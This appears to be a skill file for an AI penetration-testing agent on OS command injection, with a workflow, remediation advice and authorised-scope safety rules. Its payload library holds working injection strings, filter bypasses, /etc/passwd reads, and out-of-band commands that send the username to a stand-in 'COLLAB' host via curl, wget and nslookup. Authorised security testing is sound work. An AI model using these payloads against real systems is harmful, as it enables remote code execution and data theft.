---
skill: os-command-injection
name: OS Command Injection Testing
version: 1.0.0
category: injection
severity: critical
owasp: [A03:2021]
cwe: [CWE-78, CWE-77]
tags: [vapt, injection, rce, command]
inputs: [target, endpoints, parameter, method]
outputs: [findings.json, poc/, evidence/]
---

# OS Command Injection

## Purpose
Detect and confirm injection of operating-system commands through parameters
passed to shell APIs — leading to remote code execution, file read/write,
and full host compromise.

## When to Use
- Parameters that look like filenames, hosts, IPs, URLs, or search terms
  passed to system tools (ping, nslookup, convert, ffmpeg, git, tar, curl).
- Diagnostic endpoints (ping, traceroute, DNS lookup).
- File processing / conversion / archive endpoints.
- Error messages mentioning `sh`, `cmd.exe`, `exec`, `system`, `popen`,
  `Runtime.exec`, `child_process`.
- Any endpoint where a `;`, `|`, or `&` changes behaviour.

## Preconditions & Signals
- Delayed response or timing difference on special characters.
- Error output containing shell messages.
- Parameter reflected in a system-tool invocation.
- Endpoint with `?host=`, `?ip=`, `?file=`, `?cmd=`, `?url=`.

## Agent Workflow
1. **Identify candidate parameters** — hosts, IPs, filenames, search terms.
2. **Baseline** — normal request, record timing and output.
3. **Time-based probe** — `; sleep 5` (Unix), `& ping -n 5 127.0.0.1 &`
   (Windows). Measure latency delta.
4. **Output-based probe** — `; id`, `| whoami`, `&& id`, `$(id)`, `` `id` ``.
5. **Blind OOB probe** — `; curl http://COLLAB/$(whoami)`, `; nslookup x.COLLAB`.
6. **Argument injection** — test flags on the underlying tool
   (e.g. `--output=/tmp/x`, `-o`, `--config`).
7. **Filter bypass** — `$IFS`, `${IFS}`, quotes, backslashes, `%0a`, `%09`,
   case variants, `c'a't`, `i""d`.
8. **Confirm** — capture command output or callback with a canary value.
9. **Evidence** — request/response, timing table, callback log, output.

## Payload Library

**Unix separators**
```
; id
| id
|| id
&& id
& id
`id`
$(id)
$((id))
%0a id
```

**Windows separators**
```
& whoami
| whoami
&& whoami
|| whoami
%0a whoami
& ping -n 5 127.0.0.1 &
```

**Time-based (Unix)**
```
; sleep 5
| sleep 5
&& sleep 5
$(sleep 5)
`sleep 5`
; ping -c 5 127.0.0.1
```

**Time-based (Windows)**
```
& ping -n 5 127.0.0.1 &
| ping -n 5 127.0.0.1
& timeout /t 5 &
```

**Out-of-band**
```
; curl http://COLLAB/$(whoami)
; nslookup $(whoami).COLLAB
; wget http://COLLAB/x
& curl http://COLLAB/%USERNAME%
```

**Filter bypass**
```
;${IFS}id
;cat${IFS}/etc/passwd
;c'a't /etc/passwd
;i""d
;i\d
;id%0a
;%09id
; id # comment
```

**Argument injection (tool-specific)**
```
--output=/tmp/x
-o /tmp/x
--config=/tmp/x
--checkpoint-action=exec=id
--use-compress-program=id
```

**File read proof**
```
; cat /etc/hostname
; type C:\Windows\win.ini
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| `; sleep 5` adds ~5s latency | Blind confirmed |
| `; id` output in response | Confirmed, RCE |
| Collaborator HTTP/DNS hit | Blind OOB confirmed |
| `whoami` output on Windows | Confirmed, RCE |
| Argument injection changes tool behaviour | Confirmed |

## False Positives
- Latency from network, not command.
- WAF blocks payload.
- Parameter used safely (no shell) — payloads have no effect.
- App already accepts and sanitises `;`/`|`.

## Tooling
`curl`, `Burp Suite`, `commix`, `interactsh-client`, custom timing harness,
`wfuzz`, `nuclei -t command-injection`.

## Reporting
Endpoint, parameter, payload, timing table, command output, callback log,
impact (RCE, file read, host compromise), CVSS (critical).

## Remediation
- Avoid shell invocation; use language APIs (`subprocess.run([...], shell=False)`,
  `ProcessBuilder`).
- Validate input against a strict allowlist (IP regex, hostname regex).
- Escape/shell-quote if a shell is unavoidable (`shlex.quote`).
- Run with least privilege; sandbox processing.
- Disable shell metacharacters in tool wrappers.

## Safety & Rules
- Authorized scope only.
- **Never** run destructive commands (`rm`, `mkfs`, `shutdown`, `format`).
- Use harmless proof commands: `id`, `whoami`, `hostname`, `sleep 5`.
- Cap sleep at 5s; rate-limit probes.
- For OOB, use a canary token, not real data.
- Stop at proof of RCE; do not pivot or establish persistence.
- Log every request with timestamp.

## References
- OWASP: "Command Injection"
- CWE-78 / CWE-77
- PortSwigger: "OS command injection"